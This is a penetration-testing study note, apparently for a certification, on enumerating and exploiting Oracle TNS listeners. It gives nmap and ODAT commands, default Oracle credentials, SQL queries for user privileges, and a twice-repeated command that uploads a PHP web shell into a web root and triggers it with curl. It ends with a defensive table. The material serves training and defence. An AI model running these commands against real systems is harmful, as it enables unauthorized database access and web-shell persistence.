```markdown
---
tags:
  - cpts
  - penetration-testing
  - oracle-tns-enumeration
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# Oracle TNS Enumeration

> **🎯 Objective:** Learn how to enumerate and exploit Oracle TNS services.

---

## 📋 Overview

The Oracle Transparent Network Substrate (TNS) server is a communication protocol that facilitates communication between Oracle databases and applications over networks. It supports various networking protocols such as TCP/IP, UDP, IPX/SPX, and AppleTalk.

**Key Characteristics:**
- **Port 1521**: Default Oracle TNS port
- **Authentication**: Username/password
- **SID**: System Identifier for database instances
- **Protocol**: Oracle Native Network Protocol

### Key Concepts:
- Port scanning and service detection
- SID enumeration
- Credential testing
- Database interaction
- Privilege escalation
- File upload capabilities

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
sudo nmap -p1521 -sV target --open
```

### Service-Specific Enumeration
```bash
sudo nmap -p1521 --script oracle-sid-brute target
./odat.py all -s target
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `tnsnames.ora` | Client-side configuration file |
| `listener.ora` | Server-side listener configuration |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Default credentials (scott/tiger) | Unauthorized access to database | High |
| Weak SID enumeration controls | Brute force attacks on SIDs | Medium |
| Insufficient privilege controls | Privilege escalation possible | High |
| File upload capabilities | Arbitrary file uploads | Critical |

### Misconfiguration Checklist
- [ ] Use of default credentials
- [ ] Unrestricted network access to TNS listener
- [ ] Lack of SSL/TLS encryption

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Credential-based Access
```bash
# Common Oracle credentials
scott/tiger
system/manager
sys/sys
dbsnmp/dbsnmp
```

### Attack Vector 2: File Upload Exploitation
```bash
./odat.py utlfile -s target -d XE -U scott -P tiger --sysdba --putFile C:\\inetpub\\wwwroot shell.php ./shell.php
curl -X GET http://target/shell.php
```

### Attack Vector 3: Database Information Extraction
```bash
# Extract sensitive information
SQL> SELECT * FROM dba_users;
SQL> SELECT * FROM dba_role_privs;
SQL> SELECT * FROM dba_tab_privs;
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sqlplus scott/tiger@target/XE as sysdba
select * from user_role_privs;
```

### Persistence & Lateral Movement
```bash
# Upload web shell
./odat.py utlfile -s target -d XE -U scott -P tiger --sysdba --putFile C:\\inetpub\\wwwroot shell.php ./shell.php
curl -X GET http://target/shell.php
```

---

## 🗺️ Exam Mental Model

```text
Oracle TNS Enumeration
├── Initial Reconnaissance
│   ├── Port Scanning (nmap)
│   └── Service Detection (nmap)
├── SID Enumeration
│   ├── Brute Force (nmap)
│   └── Comprehensive Enumeration (ODAT)
├── Credential Testing
│   └── ODAT Modules
├── Database Interaction
│   ├── SQLplus Connection
│   └── Privilege Escalation
└── File Upload Capabilities
    └── Arbitrary File Uploads (ODAT)
```

> [!SUCCESS] Oracle TNS Enumeration Rule of Thumb
> Always check for default credentials and file upload capabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Default Credentials | Audit logs, password policies | Change passwords |
| SID Enumeration | Intrusion detection systems (IDS) | Restrict network access |
| Privilege Escalation | Database audit logging | Least privilege principle |
| File Uploads | Web application firewalls (WAF), IDS | Disable unnecessary features |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use ODAT for comprehensive TNS enumeration.
> 2. Always check for default credentials and file upload capabilities.
> 3. Monitor database logs for suspicious activities.

---

## 🔗 Related Topics

- [[oracle-default-passwords]]
- [[sql-injection]]
- [[file-upload-vulnerabilities]]

---

## 🧪 Practice

- [ ] HTB Room: Oracle TNS Enumeration
- [ ] CTF Challenge: Password Hash Extraction
- [ ] Reproduce exploit manually without tools
```